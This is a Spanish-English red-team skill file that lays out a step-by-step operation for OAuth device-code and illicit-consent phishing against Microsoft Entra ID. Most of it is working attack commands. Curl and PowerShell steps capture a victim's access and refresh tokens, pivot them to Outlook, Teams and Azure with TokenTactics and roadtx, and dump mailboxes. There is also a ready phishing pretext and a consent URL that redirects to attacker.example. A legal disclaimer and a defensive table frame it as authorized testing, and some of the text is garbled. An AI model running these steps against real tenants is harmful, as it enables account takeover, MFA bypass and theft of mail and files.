---
name: attacking-oauth-with-device-code-phishing
description: Ejecuta OAuth 2.0 device-code y illicit-consent phishing attacks contra
  Microsoft Entra ID, mediante TokenTácticas-style tooling a steal acceso y refresh
  tokens, evadir MFA, y pivot across Microsoft 365 services. Usa para authorized
  red-team engagements simulating device-code o consent-grant phishing contra a
  tenant you tener explicit escrito permission a probar.
domain: cybersecurity
subdomain: identity-access-management
tags:
- device-code-phishing
- oauth
- entra-id
- token-theft
- mfa-bypass
- illicit-consent
- tokentactics
- red-team
nist_csf:
- PR.AA-03
mitre_attack:
- T1528
---
# Atacando OAuth con Phishing de Device Code

> **Aviso Legal:** Esta habilidad es para pruebas de seguridad autorizadas, engagements de red team y fines educativos solo. El phishing de device-code y consent-grant manipula a usuarios reales en autorizar acceso controlado por el atacante a identidades corporativas. Ejecutar solo contra tenants que tú poseas o tengas autorización escrita explícita (rules of engagement) para probar. Su uso no autorizado viola la Ley de Fraude y Abuso de Computadoras y leyes equivalentes en todo el mundo.

## Descripción general

El OAuth 2.0 Authorization Grant por dispositivo (RFC 8628) fue diseñado para dispositivos con restricciones de entrada (smart TVs, herramientas CLI) que no pueden presentar fácilmente un login basado en navegador. Un dispositivo solicita códigos cortos `user_code` y `device_code`, muestra el código `user_code` y una URL de verificación al usuario, y consulta el endpoint de tokens mientras el usuario se autentica en un dispositivo completamente funcional separado. Los atacantes aprovechan este flujo: en lugar de una smart TV, el "dispositivo" es la máquina del atacante. El atacante inicia la solicitud de device-code, luego phishes a la víctima para que visite la página legítima de verificación de Microsoft (`https://microsoft.com/devicelogin`) y entre el código `user_code` generado por el atacante. Como la víctima se autentica en la página real de Microsoft — completando MFA — los tokens resultantes se generan en la sesión de polling del atacante. Esto bypassa completamente el MFA: el segundo factor es satisfecho por la víctima, pero los tokens bearer llegan al atacante (mapeado a MITRE ATT&CK **T1528 — Steal Application Access Token**).

Microsoft Threat Intelligence, Volexity y Proofpoint documentaron un crecimiento agudo en phishing de device-code hasta 2025, con actores alineados con Rusia (seguídos por Microsoft como Storm-2372) entre los más prolíficos. Los informes de Mandiant M-Trends destacan igualmente el robo de tokens OAuth como un vector líder para acceso inicial en la nube. Una técnica estrechamente relacionada es el **grant de consentimiento ilícito** ("phishing OAuth"): el atacante registra una aplicación multiinquilino y engaña a la víctima haciendo clic en un `/adminconsent` o URL de consentimiento del usuario, otorgando permisos delegados al Microsoft Graph (Mail.Read, files.ReadWrite.all, offline_access) que persisten independientemente de los restablecimientos de contraseña. Esta habilidad cubre ambas técnicas, además de la reutilización de tokens a través de servicios Microsoft 365 mediante TokenTácticas y la validación/mapeo de acceso con ROADtools.

La propiedad definitoria que explotan los equipos rojos: los tokens de acceso generados mediante el flujo de device-code son válidos aproximadamente durante 60-90 minutos, pero el refresh token (con `offline_access` scope) sobrevive hasta por 90 días y puede ser revalidado para obtener nuevos tokens contra cualquier recurso first-party al que el cliente esté autorizado a solicitar — Outlook, SharePoint, Teams, Azure Resource Manager — lo que permite un acceso duradero, independiente del MFA.

## Cuándo usarlo

- Durante un engagement de red team o assumed-breach dirigido a Microsoft 365 / Entra ID donde el ingeniería social está en scope
- Cuando se validan políticas de Conditional Access, la aplicación de MFA y controles de protección de tokens contra técnicas reales de phishing
- Cuando se prueba si una organización restringe el flujo OAuth device-code o bloquea consentimientos de aplicaciones multiinquilino no verificadas
- Cuando se demuestre el riesgo de bypass del MFA para justificar controles de autenticación resistente al phishing (FIDO2) y enlace de tokens
- Cuando se construyen detecciones (emparejado con la habilidad blue-team `hunting-saas-sso-token-abuse`) y necesitas telemetría realista

## Requisitos previos

- Autorización escrita / rules of engagement explícitamente permitiendo phishing y robo de tokens contra el tenant objetivo
- Un canal controlado para entrega de pretextos (infraestructura de phishing autorizada o una cuenta interna de prueba)
- Host del atacante con Linux o Windows, Python 3.8+ y PowerShell 7+
- TokenTácticas (PowerShell) y ROADtools (Python) instalados:
  ```bash
  # ROADtools (roadrecon + roadtx) â€” Dirk-jan Mollema / Outsider Security
  pip install roadtools roadtools_auth
  # roadtx (ROADtools Token eXchange) ships in roadtools_auth
  roadtx --help

  # TokenTactics v2 (rvrsh3ll)
  git clone https://github.com/rvrsh3ll/TokenTactics.git
  pwsh -c "Import-Module ./TokenTactics/TokenTactics.psd1"
  ```
- Familiaridad con los tipos de grant OAuth 2.0, estructura JWT y scopes del Microsoft Graph

## Objetivos

- Iniciar una solicitud de código de dispositivo contra Entra ID mediante un cliente first-party
- Entregar un pretexto convincente que impulse a la víctima hacia la página real de login de Microsoft por dispositivo
- Consultar el endpoint de tokens y capturar los tokens de acceso y refresh de la víctima
- Revalidar tokens de refresh en recursos Microsoft 365 (Graph, Outlook, Azure Management) para ampliar el acceso
- Ejecutar la variante illicit-consent al registrar y phishing consentimiento para una aplicación multiinquilino maliciosa
- Enumerar recursos accesibles y datos con ROADtools para demostrar impacto
- Documentar el bypass del MFA y producir recomendaciones de remediación

## Mapeo de MITRE ATT&CK

| ID | Técnica | Aplicación en esta habilidad |
|----|---------|-----------------------------|
| T1528 | Steal Application Access Token | Phishing del flujo device-code / consent grant produce tokens OAuth de acceso y refresh controlados por el atacante que pueden reutilizarse para acceder a servicios en la nube sin volver a autenticar |

Técnicas relacionadas frecuentemente encadenadas: **T1566** Phishing (entrega), **T1550.001** Application Access Token (replay de tokens robados), **T1098.003** Account Manipulation: Additional Cloud Roles (persistencia del consentimiento).

## Flujo de trabajo

### Fase 1: Iniciar la Solicitud de Código de Dispositivo

El atacante solicita un código de dispositivo a Entra ID, eligiendo un cliente first-party que la víctima confíe implícitamente. El cliente ID de Microsoft Office `d3590ed6-52b3-4102-aeff-aad2292ab01c` es comúnmente usado porque está pre-autorizado para recursos first-party amplios.

1. Solicitar el código de dispositivo directamente mediante el endpoint de tokens:
   ```bash
   # client_id = Microsoft Office; scope requests offline_access for a long-lived refresh token
   curl -s -X POST \
     'https://login.microsoftonline.com/organizations/oauth2/v2.0/devicecode' \
     -d 'client_id=d3590ed6-52b3-4102-aeff-aad2292ab01c' \
     -d 'scope=https://graph.microsoft.com/.default offline_access' | tee devicecode.json
   ```
2. La respuesta JSON contiene los campos que se explotan:
   ```json
   {
     "user_code": "B7HVQXKZ2",
     "device_code": "GMMhmHCXhWEzkobqIHGG_EnNYYsAkukHspeYUk9E8...",
     "verification_uri": "https://microsoft.com/devicelogin",
     "expires_in": 900,
     "interval": 5,
     "message": "To sign in, use a web browser to open the page https://microsoft.com/devicelogin and enter the code B7HVQXKZ2 to authenticate."
   }
   ```
3. Notar la ventana de validez de 15 minutos (`expires_in: 900`) — el pretexto debe impulsar a la víctima a autenticarse rápidamente.

   Equivalente mediante TokenTácticas (maneja el polling automáticamente):
   ```powershell
   Import-Module ./TokenTactics/TokenTactics.psd1
   # Generates a device code and begins polling; prints the user_code to phish
   Get-AzureToken -Client MSGraph
   ```

### Fase 2: Entregar el Pretexto

El mensaje de phishing no debe contener un enlace para recolección de credenciales — la víctima se autentica en la página real de Microsoft, lo que vence la sospecha del usuario y el MFA.

1. Crear un pretexto que haga referencia a la URL genuina `https://microsoft.com/devicelogin` y al código `user_code` (por ejemplo: "IT está inscribiendo tu cuenta en los nuevos equipos Rooms; abre microsoft.com/devicelogin e ingresa el código B7HVQXKZ2 dentro de 15 minutos").
2. Enviar mediante infraestructura de phishing autorizada. Los enlaces hiperreferenciados a menudo terminan en spam, así que presenta la URL y el código como texto plano.
3. Programar la entrega al inicio del ciclo de polling para asegurar que el código esté fresco.

### Fase 3: Consultar y Capturar Tokens

Mientras la víctima se autentica y aprueba, consultar el endpoint de tokens con `device_code` hasta que se emitan los tokens.

1. Consultar en el intervalo especificado por el servidor `interval` (5 segundos); `authorization_pending` es esperado hasta que la víctima complete el inicio de sesión:
   ```bash
   DEVICE_CODE=$(python -c "import json;print(json.load(open('devicecode.json'))['device_code'])")
   while true; do
     RESP=$(curl -s -X POST \
       'https://login.microsoftonline.com/organizations/oauth2/v2.0/token' \
       -d 'grant_type=urn:ietf:params:oauth:grant-type:device_code' \
       -d 'client_id=d3590ed6-52b3-4102-aeff-aad2292ab01c' \
       -d "device_code=${DEVICE_CODE}")
     echo "$RESP" | grep -q access_token && { echo "$RESP" > tokens.json; break; }
     echo "$RESP" | grep -q authorization_pending || echo "$RESP"
     sleep 5
   done
   ```
2. En éxito, la respuesta devuelve `access_token`,
efresh_token`, `id_token`, `expires_in`, and the granted `scope`.
3. Decodificar el token de acceso para confirmar la identidad capturada, audiencia y scopes:
   ```bash
   python -c "import json,base64;p=json.load(open('tokens.json'))['access_token'].split('.')[1];print(json.loads(base64.urlsafe_b64decode(p+'=='*(-len(p)%4))))"
   ```

### Fase 4: Revalidación en Recursos Microsoft 365

El refresh token (con `offline_access`) puede ser revalidado para tokens con scopes de otros recursos first-party, ampliando el acceso más allá del alcance original.

1. Usar las funciones de refresh de TokenTácticas para pivotear el refresh token a servicios específicos:
   ```powershell
   # $response holds the device-code result from Get-AzureToken
   $rt = $response.refresh_token
   Invoke-RefreshToOutlookToken          -domain target.com -refreshToken $rt   # mailbox access
   Invoke-RefreshToMSGraphToken          -domain target.com -refreshToken $rt   # Graph
   Invoke-RefreshToMSTeamsToken          -domain target.com -refreshToken $rt   # Teams
   Invoke-RefreshToAzureCoreManagementToken -domain target.com -refreshToken $rt # ARM
   Invoke-RefreshToSubstrateToken        -domain target.com -refreshToken $rt
   ```
2. Equivalente mediante roadtx, revalidar el refresh token para un recurso nuevo:
   ```bash
   roadtx refreshtokento \
     -r "$(python -c "import json;print(json.load(open('tokens.json'))['refresh_token'])")" \
     -c d3590ed6-52b3-4102-aeff-aad2292ab01c \
     -s https://graph.microsoft.com/.default
   ```
3. Demostrar acceso al buzón para probar impacto (solo lectura, con alcance según las reglas del engagement):
   ```powershell
   Invoke-DumpOWAMailboxViaMSGraphApi -AccessToken $response.access_token -mailFolder Inbox
   ```

### Fase 5: Variante Ilícito de Consentimiento

En lugar del device-code, registrar una aplicación multiinquilino maliciosa y phishing al usuario para otorgar permisos delegados al Graph para un acceso duradero e independiente de restablecimientos de contraseña.

1. Registrar una aplicación multiinquilino en el tenant del atacante solicitando scopes delegados como `Mail.Read`, `Files.ReadWrite.All`, `offline_access`.
2. Construir una URL de consentimiento del usuario y phishing:
   ```text
   https://login.microsoftonline.com/common/oauth2/v2.0/authorize?
     client_id=<ATTACKER_APP_ID>
     &response_type=code
     &redirect_uri=https://attacker.example/callback
     &response_mode=query
     &scope=offline_access%20Mail.Read%20Files.ReadWrite.All
     &state=12345
   ```
3. Cuando la víctima otorgue el consentimiento, intercambiar el código devuelto `code` por tokens:
   ```bash
   curl -s -X POST 'https://login.microsoftonline.com/common/oauth2/v2.0/token' \
     -d 'client_id=<ATTACKER_APP_ID>' \
     -d 'grant_type=authorization_code' \
     -d 'code=<AUTH_CODE>' \
     -d 'redirect_uri=https://attacker.example/callback' \
     -d 'client_secret=<APP_SECRET>' \
     -d 'scope=offline_access Mail.Read Files.ReadWrite.All'
   ```
4. El consentimiento OAuth persiste como un grant de service-principal en el tenant de la víctima hasta que un administrador lo revoca (`Remove-MgServicePrincipalOauth2PermissionGrant`).

### Fase 6: Enumerar Impacto con ROADtools

1. Autenticar roadrecon con el token / refresh token capturado y volcar el directorio:
   ```bash
   roadrecon auth --refresh-token "$(python -c "import json;print(json.load(open('tokens.json'))['refresh_token'])")" \
     -c d3590ed6-52b3-4102-aeff-aad2292ab01c
   roadrecon gather
   roadrecon gui   # browse users, groups, app registrations, role assignments
   ```
2. Identificar accesos de alto valor: asignaciones de roles, aplicaciones propias, sitios SharePoint accesibles y consentimientos adicionales.
3. Registrar exactamente qué datos y roles alcanzó el robo de tokens para el informe del engagement.

## Herramientas y recursos

| herramienta | Propósito | Fuente |
|------|---------|--------|
| TokenTácticas v2 | Generar códigos de dispositivo y refresh tokens a través de servicios M365 | https://github.com/rvrsh3ll/TokenTactics |
| ROADtools (roadrecon / roadtx) | Intercambio de tokens, enumeración del directorio, mapeo de acceso | https://github.com/dirkjanm/ROADtools |
| AADInternals | Kit PowerShell para ataques y reconocimiento en Entra ID | https://github.com/Gerenios/AADInternals |
| RFC 8628 | Especificación del OAuth 2.0 Authorization Grant por dispositivo | https://datatracker.ietf.org/doc/html/rfc8628 |
| Microsoft / Storm-2372 advisory | Análisis de campaña de phishing device-code | https://www.microsoft.com/en-us/security/blog/ |
| Mandiant M-Trends | Informes sobre tendencias en el robo de tokens OAuth | https://cloud.google.com/security/resources/m-trends |

## Recomendaciones Defensivas

| control | Efecto |
|---------|--------|
| Política de Conditional Access bloqueando el flujo device-code para usuarios que no lo necesitan | Elimina la superficie de ataque para la mayoría de los usuarios |
| MFA resistente al phishing (FIDO2 / passkeys) + protección de tokens (token binding) | Tokens vinculados no pueden ser reproducidos fuera del dispositivo de la víctima |
| Restringir consentimiento de usuario a publicadores verificados / requerir consentimiento administrativo | Bloquea los grants ilícitos de consentimiento |
| Frecuencia de inicio de sesión + tiempos de sesión más cortos en redes no confiables | Limita la longevidad del refresh-token |
| Supervisar `AADNonInteractiveUserSignInLogs` para grants device-code y uso anómalo de tokens | Detección (ver `hunting-saas-sso-token-abuse`) |

## Criterios de validación

- [ ] La solicitud de código de dispositivo devolvió un `user_code` válido y `device_code`
- [ ] El pretexto fue entregado haciendo referencia a la página real de login por dispositivo de Microsoft (sin enlace de recolección)
- [ ] El endpoint de tokens fue consultado y se capturaron `access_token` + 
efresh_token`
- [ ] El token de acceso fue decodificado para confirmar la identidad, audiencia y scopes capturados
- [ ] El refresh token fue revalidado con éxito en al menos un recurso adicional M365
- [ ] Se demostró el bypass del MFA (la víctima completó el MFA; el atacante posee tokens útiles)
- [ ] La variante illicit-consent fue probada o documentada como fuera de scope
- [ ] Los recursos accesibles fueron enumerados con ROADtools y registrados
- [ ] Se entregaron recomendaciones de remediación (bloqueo CA device-code, FIDO2, restricciones de consentimiento)